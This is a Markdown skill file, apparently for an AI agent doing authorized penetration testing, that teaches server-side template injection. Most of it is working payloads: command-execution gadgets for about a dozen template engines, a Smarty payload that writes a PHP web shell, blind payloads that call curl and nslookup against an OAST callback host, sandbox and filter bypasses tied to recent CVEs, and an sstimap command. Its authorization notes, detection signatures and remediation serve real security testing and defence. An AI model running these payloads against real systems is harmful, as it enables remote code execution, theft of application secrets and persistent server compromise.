---
name: godmode-ssti
description: "Server-side template injection for authorized web testing: detect, fingerprint, and exploit SSTI to RCE across Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty, Mako, ERB/Slim, Thymeleaf+SpEL, Handlebars, and Expression Language engines. Covers the polyglot detection funnel, per-engine fingerprinting via differential math/error output, engine-specific RCE primitives, sandbox escapes (Jinja2 attr/str.format, Twig filter/map, Freemarker Execute/ObjectConstructor), blind SSTI via OAST and timing, and the line between CSTI (client) and SSTI (server). Load when a user-controlled value is rendered by a server-side template — name/profile fields, email/PDF/report templates, subject lines, error pages, filename rendering, or any `{{ }}`/`${ }`/`#{ }`/`<%= %>` reflection."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / Template engine"
severity: critical
difficulty: advanced
triggers:
  - "ssti"
  - "server-side template injection"
  - "template injection"
  - "jinja2 rce"
  - "twig rce"
  - "freemarker injection"
  - "thymeleaf spel"
  - "{{7*7}}"
  - "template engine exploit"
  - "sandbox escape template"
tags:
  - injection
  - web
  - rce
  - owasp-top-10
mitre:
  - T1190
  - T1059
cwe:
  - CWE-1336
  - CWE-94
  - CWE-917
owasp:
  - "A03:2021"
  - "WSTG-INPV-18"
capec:
  - CAPEC-242
tools:
  - burp-suite
  - tplmap
  - sstimap
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-rce
  - godmode-xss
  - godmode-ssrf
  - godmode-xxe
authorization: required
sources:
  - title: "PortSwigger Research — Server-Side Template Injection (James Kettle)"
    url: "https://portswigger.net/research/server-side-template-injection"
    kind: research
  - title: "PortSwigger Web Security Academy — Server-side template injection"
    url: "https://portswigger.net/web-security/server-side-template-injection"
    kind: docs
  - title: "OWASP WSTG — Testing for Server-Side Template Injection (WSTG-INPV-18)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection"
    kind: standard
  - title: "PayloadsAllTheThings — Server Side Template Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection"
    kind: research
  - title: "Check Point Research — SSTI: transforming web apps from assets to liabilities"
    url: "https://research.checkpoint.com/2024/server-side-template-injection-transforming-web-applications-from-assets-to-liabilities/"
    date: "2024"
    kind: research
  - title: "NVD — CVE-2025-27516 (Jinja2 attr filter sandbox breakout)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-27516"
    date: "2025-03"
    kind: cve
  - title: "NVD — CVE-2024-56201 (Jinja2 compiler sandbox bypass via filename+content)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-56201"
    date: "2024-12"
    kind: cve
  - title: "A Survey of the Overlooked Dangers of Template Engines (arXiv 2405.01118)"
    url: "https://arxiv.org/html/2405.01118v1"
    date: "2024-05"
    kind: research
  - title: "NVD — CVE-2025-59340 (Jinjava sandbox bypass → arbitrary Java class instantiation)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-59340"
    date: "2025-09"
    kind: cve
  - title: "Reversing CVE-2026-25526: Jinjava sandbox bypass → arbitrary file read"
    url: "https://av4nth1ka.github.io/jinjava-rce-cve-2026-25526"
    date: "2026"
    kind: writeup
  - title: "GitLab Advisory DB — Jinja2 CVE-2025-27516 (attr filter sandbox breakout, fixed 3.1.6)"
    url: "https://advisories.gitlab.com/pkg/pypi/jinja2/CVE-2025-27516/"
    date: "2025-03"
    kind: advisory
  - title: "Snyk — EJS template RCE (prototype-pollution-gated; fixed 3.1.7+/3.1.10+)"
    url: "https://security.snyk.io/package/npm/ejs"
    kind: advisory
  - title: "LinuxSecurity — Handlebars SSTI server code execution (2025)"
    url: "https://linuxsecurity.com/news/server-security/handlebars-ssti-server-code"
    date: "2025"
    kind: writeup
  - title: "HackTricks — SSTI (Server Side Template Injection)"
    url: "https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection"
    kind: research
---

# Server-Side Template Injection — Offensive Testing Methodology

SSTI happens when user input is concatenated into a template that the server then *evaluates*, rather than passed as data to a pre-compiled template. Because template engines expose language internals (objects, methods, reflection), SSTI usually escalates to **remote code execution**. The engine determines everything: the same `{{7*7}}` that returns `49` in Jinja2/Twig means nothing in Freemarker (`${7*7}`) or ERB (`<%= 7*7 %>`). Detection → fingerprint → engine-specific RCE is the whole game.

> **Authorization:** SSTI is an RCE primitive. Only test inputs in a written, authorized scope; prove execution with benign commands (OAST callback, `id`, a canary file) and gate anything that modifies the host. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find template-rendered inputs:** anything the server echoes after processing — names, bios, email/PDF/report bodies, subject lines, filenames, error messages, admin-editable templates.
2. **Detect** with a math polyglot; separate SSTI (server evaluates) from plain reflection (XSS) and from CSTI (client evaluates).
3. **Fingerprint** the exact engine via differential responses to engine-specific syntax.
4. **Exploit** with that engine's RCE/sandbox-escape primitive.
5. **Blind?** Use OAST (DNS/HTTP callback) or timing to confirm and exfiltrate.
6. **Prove impact safely**, then report engine + sink + fix.

---

## Detection & Triage

### The detection funnel (PortSwigger/Kettle)

Start with a polyglot that errors in a plain-text context but evaluates in a template context:

```text
${{<%[%'"}}%\     -> an error here means your input reaches a parser (template or expression)
```

Then confirm *server-side evaluation* with math that differs between engines:

```text
{{7*7}}        -> 49  => Jinja2, Twig, Nunjucks (Python/PHP/JS)
{{7*'7'}}      -> 49 (Jinja2)   vs   7777777 (Twig)      # splits Jinja2 from Twig
${7*7}         -> 49  => Freemarker, Velocity (via #set), Thymeleaf, JSP EL, Spring EL
#{7*7}         -> 49  => Ruby (slim/some), JSF EL
<%= 7*7 %>     -> 49  => ERB (Ruby), EJS (Node)
@(7*7)         -> 49  => Razor (.NET)
*{7*7} / ~{}   ->      => Thymeleaf expression types
```

Decision tree:

- `{{7*7}}` → `49` but `${7*7}` → literal → **brace engine** (Jinja2/Twig/Nunjucks). Use `{{7*'7'}}` to split.
- `${7*7}` → `49` → **Freemarker/Velocity/EL/Thymeleaf**; fingerprint further below.
- `<%= 7*7 %>` → `49` → **ERB/EJS**.
- Math reflects literally everywhere but `<script>`-executes → that's **CSTI/XSS**, not SSTI (`godmode-xss`).
- Nothing reflects but the app sends emails/PDFs/reports → **blind SSTI**; plant a payload and watch for OAST.

### Fingerprint deeper

```text
# Jinja2 vs Twig (both {{ }})
{{7*'7'}}            49 => Jinja2    7777777 => Twig
{{settings}} / {{config}}            => Jinja2/Flask (dumps config, often secrets)
# Freemarker vs Velocity (both ${ } / #set)
${"freemarker.template.utility.Execute"?new()}   # Freemarker-only class
#set($x=1)$x                                      # Velocity directive
# Smarty (PHP)
{$smarty.version}
# Mako (Python)
${7*7} and <%  %> blocks, ${"".__class__}
# ERB (Ruby)
<%= 7*7 %>   <%= `id` %>
```

---

## Exploitation (per-engine RCE primitives)

> Prove with a benign command first (`id`, OAST callback). Exact gadget chains shift between language/engine versions — verify against the target's build.

### Jinja2 / Flask (Python)

```python
# recon the object graph
{{ config.items() }}                         # Flask config (SECRET_KEY etc.)
{{ ''.__class__.__mro__[1].__subclasses__() }}  # find a class with os access
# modern reliable RCE gadget (no brittle subclass index)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
# sandboxed (SandboxedEnvironment)? see CVE-2024-56201 / CVE-2025-27516 below for escapes.
```

### Twig (PHP)

```php
{{7*7}}  -> 49
{{ _self }}  {{ dump(app) }}
# RCE via filter/map (Symfony) or registered functions
{{ ['id']|filter('system') }}
{{ ['id']|map('system')|join }}
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
```

### Freemarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
# ObjectConstructor / newer builds
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder","id").start()}
```

### Velocity (Java)

```java
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

### Thymeleaf + Spring EL (Java)

```java
# expression-injection context (fragment/inline)
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
# preprocessing expression (double underscore) is the common RCE route in Thymeleaf
```

### Pebble (Java)

```java
{{ beans.someBean }} ...
{% set cmd = 'id' %}{{ (null|date).getClass().forName('java.lang.Runtime')... }}  # version-specific
```

### Smarty (PHP)

```php
{system('id')}
{php}system('id');{/php}        # older Smarty with {php} enabled
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[0]); ?>",self::clearConfig())}
```

### Mako (Python)

```python
${__import__('os').popen('id').read()}
<% import os %>${os.popen('id').read()}
```

### ERB / Slim (Ruby) & EJS (Node)

```ruby
<%= `id` %>              # ERB
<%= system('id') %>
<%= IO.popen('id').read %>
```
```javascript
<%= global.process.mainModule.require('child_process').execSync('id') %>   // EJS
```

### Handlebars (Node, logic-less — needs a prototype/helper gadget)

```javascript
# Handlebars has no eval; RCE needs a require/constructor gadget via the runtime or a helper.
{{#with "s" as |string|}}{{#with split as |conslist|}} ... {{/with}}{{/with}}
# Treat Handlebars RCE as gadget-dependent; confirm the available helpers/objects first.
```

---

## Payload Arsenal

The per-engine RCE primitives above cover the main path. The **exhaustive set** — the full detection funnel, every fingerprint probe, multiple RCE gadget chains per engine (Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty, Mako, ERB/Slim, Thymeleaf+SpEL, Handlebars, Nunjucks, Pug, EJS, Mustache, Razor, Jinjava, Groovy/GString, Go `text/template`), sandbox-escape chains, and blind/OAST variants — is in [`arsenal.md`](arsenal.md). **Detect → fingerprint → pick the engine's gadget**; gadgets are version-pinned, so verify against the target build and prefer stable gadgets over subclass-index ones.

```text
# DETECT (does input reach a parser?)  then confirm server-side evaluation:
${{<%[%'"}}%\
{{7*7}} ->49 (Jinja2/Twig/Nunjucks)   ${7*7} ->49 (Freemarker/Velocity/EL/Thymeleaf)
<%= 7*7 %> ->49 (ERB/EJS)             #{7*7} ->49 (Ruby slim / JSF EL)   @(7*7) ->49 (Razor)
# SPLIT brace engines
{{7*'7'}} -> 49 Jinja2 | 7777777 Twig
```
```python
# Jinja2 (stable gadgets, no brittle subclass index)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```
```text
Twig (PHP):   {{ ['id']|map('system')|join }}      {{ ['id']|filter('system') }}
Freemarker:   ${"freemarker.template.utility.Execute"?new()("id")}
Velocity:     #set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
Thymeleaf:    __${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
Smarty:       {system('id')}
Mako:         ${__import__('os').popen('id').read()}
ERB:          <%= `id` %>
EJS:          <%= global.process.mainModule.require('child_process').execSync('id') %>
Jinjava:      {{''.getClass().forName('java.lang.Runtime')...}}  # see CVE-2025-59340 / 2026-25526 in arsenal.md
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify fix versions against vendor release notes before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-03 | **CVE-2025-27516 — Jinja2 `attr` filter sandbox breakout** | Jinja2 < 3.1.6 (SandboxedEnvironment) | `|attr` reached `str.format`, escaping the sandbox to call methods — NVD |
| 2024-12 | **CVE-2024-56201 — Jinja2 compiler sandbox bypass** | Jinja2 < 3.1.5 | Attacker controlling both template *content* and *filename* runs arbitrary Python — NVD |
| 2025-09 | **CVE-2025-59340 — Jinjava sandbox bypass → arbitrary Java class instantiation** | Jinjava (HubSpot's Java Jinja port) < 2.8.1 | Escapes the sandbox to instantiate arbitrary Java classes; chainable to RCE — NVD/vendor |
| 2026 | **CVE-2026-25526 — Jinjava sandbox bypass → arbitrary file read** | Jinjava 2.8.0–2.8.2 (fixed 2.8.3) | Separate sandbox bypass; template author reads arbitrary server files — patch-diff writeup |
| 2025-12 | **CVE-2025-66294 — Grav RCE via Twig sandbox bypass** | Grav CMS (see advisory for fixed version) | Twig sandbox escape → RCE — vendor advisory (confirm version in NVD) |
| 2026 | **CVE-2026-9558 — Mautic Twig templates rendered without a sandbox** | Mautic | User Twig rendered unsandboxed → SSTI/RCE — advisory |
| ongoing | **EJS RCE (prototype-pollution-gated)** | EJS < 3.1.7 (hardened 3.1.10+) | `options`/`settings` injection reaches `compile`; exploitable when the app also has prototype pollution — Snyk |
| 2025 | **Handlebars SSTI** | node Handlebars (fixed 4.7.10) | Untrusted template + allowed prototype methods/helper → code reach — advisories |
| 2024 | **SSTI research resurgence** (Grav Twig sandbox bypass, OpenMetadata Freemarker RCE CVE-2024-21624, etc.) | multiple Java/PHP engines | New sandbox escapes and SSTI→RCE chains — Check Point Research 2024 |
| 2024-05 | **Template-engine danger survey** (RCE paths catalogued per engine) | Jinja2/Twig/Freemarker/Velocity/… | Systematic map of escape primitives — arXiv 2405.01118 |
| ongoing | **Blind SSTI via email/PDF/report generators** | any server that renders user data into templated docs | OAST confirmation; payload fires in a back-end render — PortSwigger |

Before citing any CVE, confirm the number and affected versions against NVD/the vendor — never guess. Several 2025–2026 CVE numbers for CMS/library SSTI differ across trackers; verify in NVD. The Jinja2 sandbox CVEs (`2024-56201` < 3.1.5, `2025-27516` < 3.1.6) and the Jinjava CVEs confirm the rule: **sandboxes get escaped — keep them patched and treat them as defense-in-depth, not a guarantee.**

---

## Blind SSTI (OAST & timing)

```python
# Jinja2 — DNS/HTTP callback proves execution with no reflected output
{{ cycler.__init__.__globals__.os.popen('curl http://<id>.oast.site').read() }}
{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.site').read() }}
# timing fallback
{{ cycler.__init__.__globals__.os.popen('sleep 10').read() }}
```
```java
// Freemarker blind
${"freemarker.template.utility.Execute"?new()("nslookup <id>.oast.site")}
```

A unique subdomain per payload lets you attribute a delayed callback (e.g. a queued email render) to the exact field you injected.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — keyword/char/dot filter evasion per engine, string-building, attribute/item-access dunder chains, sandbox-escape chains (Jinja2 `attr`→`str.format`, `|format`, cycler/lipsum routes, the recent CVE escapes; Twig sandbox policy bypass; Freemarker resolver bypass), and WAF evasion — is in [`bypasses.md`](bypasses.md). Match to the observed filter (keyword strip vs char block vs engine sandbox). Cross-surface WAF evasion lives in `godmode-waf-bypass`.

| Defense in place | Bypass class |
|---|---|
| keyword block (`os`,`system`,`popen`,`class`) | string concat (`'po'~'pen'`), attribute/item access, `|attr`, reflection by name |
| char block (dots / quotes / underscores) | hex-escaped dunders `\x5f\x5f`, item access `['...']`, `request`/`cycler` indirection |
| direct-call filter (Twig `system` blocked) | `|filter('system')`, `|map('system')`, `registerUndefinedFilterCallback` |
| **engine sandbox** (Jinja2 SandboxedEnvironment, Twig sandbox, Freemarker resolver) | `attr`→`str.format` (CVE-2025-27516), compiler/filename route (CVE-2024-56201), Jinjava escapes (CVE-2025-59340/2026-25526), Twig policy bypass, Freemarker `TemplateClassResolver` gaps |
| output encoding only (no RCE blocked, data leaked) | `{{config}}`/`{{settings}}` config dump, error-based leakage |
| WAF signature on `{{`/`${`/`<%` | encoding, alternate delimiters, whitespace, split across params |

---

## Proving Impact (Safe PoC)

- Confirm with **`id`/`whoami`/`hostname`** or a **DNS callback** — not a destructive command.
- For data exposure, read a **non-sensitive** config value (`{{config}}` can leak `SECRET_KEY` — redact it in the report; proving you can read config is enough).
- Write a timestamped **canary file** (`/tmp/gm-<id>.txt`) rather than modifying app data to demonstrate write/exec.
- Capture the request, the engine fingerprint, the command output, and the execution context (OS user). Note that SSTI = full RCE for severity.

## Detection / Defender View

- **In logs:** template metacharacters in user fields (`{{`, `}}`, `${`, `<%`, `#{`, `?new()`, `__class__`, `__globals__`, `T(java...)`); errors referencing the template engine (`jinja2.exceptions`, `freemarker.core`, `Twig\Error`) surfacing from user input; child processes (`sh -c id`) spawned by the web app; outbound DNS/HTTP from the app host (blind SSTI exfil).
- **Signatures/queries:** EDR for the web/app process spawning shells; WAF rules for template-engine syntax and reflection gadgets; alert on `SECRET_KEY`/config access patterns.
- **Hunt:** app rendering user-supplied strings as templates (code review / dynamic template names); email/report workers executing OS commands; unexpected `popen`/`ProcessBuilder`/`Runtime.exec` call sites fed by request data.

## Remediation

- **Never build templates from user input.** Pass user data as **context variables** to a pre-compiled, static template; do not use user input as the template string or the template *name/path*.
- If users must supply templates, use a **logic-less engine** (Mustache/plain Handlebars without dangerous helpers) and render in a **locked-down sandbox** — but treat sandboxes as defense-in-depth, not a guarantee (see the Jinja2 CVEs: sandboxes get escaped; keep them patched).
- **Disable dangerous features:** Smarty `{php}`, Freemarker `Execute`/`ObjectConstructor`/`new` built-ins (set `RESOLVER`/`TemplateClassResolver` to deny unsafe classes), Velocity introspection; Thymeleaf — avoid user-controlled expression fragments and preprocessing.
- **Run template rendering with least privilege** (separate low-priv worker, no outbound egress) so SSTI→RCE is contained.
- **Patch engines** promptly — several 2024–2025 fixes are sandbox-escape CVEs.

## Engagement Cheatsheet

```bash
# 1. detect
${{<%[%'"}}%\      then   {{7*7}}  ${7*7}  <%= 7*7 %>
# 2. split brace engines
{{7*'7'}}   -> 49 Jinja2 | 7777777 Twig
# 3. RCE
Jinja2:    {{ cycler.__init__.__globals__.os.popen('id').read() }}
Freemarker:${"freemarker.template.utility.Execute"?new()("id")}
Twig:      {{ ['id']|map('system')|join }}
ERB:       <%= `id` %>
# 4. blind
{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.site').read() }}
# 5. automate
python3 sstimap.py -u 'https://target/?name=*'        # or tplmap
# 6. prove with id/callback/canary, report engine + sink + fix
```

## Pitfalls & OPSEC

- `{{7*7}}=49` can also be **CSTI** (Angular/Vue) — confirm it evaluates *server-side* (e.g. in a response rendered without JS, or in an email/PDF) before claiming SSTI.
- Subclass-index gadgets (`__subclasses__()[132]`) are **build-specific and fragile** — prefer stable gadgets (`cycler`/`lipsum`/`request.application`).
- Sandboxed environments block many gadgets; don't declare "not exploitable" without trying known escapes and the recent CVEs.
- RCE payloads spawn processes and hit EDR — keep PoCs to `id`/callbacks; avoid reverse shells unless the ROE allows.
- Blind SSTI can fire **minutes/hours later** in a back-end worker — use unique OAST subdomains and be patient.
- Error-based leakage of `SECRET_KEY`/config is itself high-impact even without full RCE — capture it (redacted).

## Key References

- CWE-1336 (SSTI), CWE-94 (code injection), CWE-917 (EL injection); OWASP A03:2021; WSTG-INPV-18; CAPEC-242; ATT&CK T1190, T1059.
- PortSwigger Research — Server-Side Template Injection (James Kettle) — https://portswigger.net/research/server-side-template-injection
- PortSwigger Academy — SSTI — https://portswigger.net/web-security/server-side-template-injection
- OWASP WSTG — Testing for SSTI — https://owasp.org
- PayloadsAllTheThings — SSTI — https://github.com/swisskyrepo/PayloadsAllTheThings
- Check Point Research — SSTI (2024) — https://research.checkpoint.com/2024/server-side-template-injection-transforming-web-applications-from-assets-to-liabilities/
- CVEs — CVE-2025-27516, CVE-2024-56201 (Jinja2 sandbox escapes); CVE-2025-59340, CVE-2026-25526 (Jinjava); CVE-2025-66294 (Grav/Twig); CVE-2026-9558 (Mautic/Twig) — see NVD/vendor
- EJS RCE (Snyk) — https://security.snyk.io/package/npm/ejs ; Handlebars SSTI (2025)
- arXiv 2405.01118 — template-engine danger survey — https://arxiv.org/html/2405.01118v1
- Companion files in this skill folder: `arsenal.md` (full per-engine RCE gadgets + sandbox escapes), `bypasses.md` (full filter/sandbox/WAF bypasses)
- HackTricks — SSTI — https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection
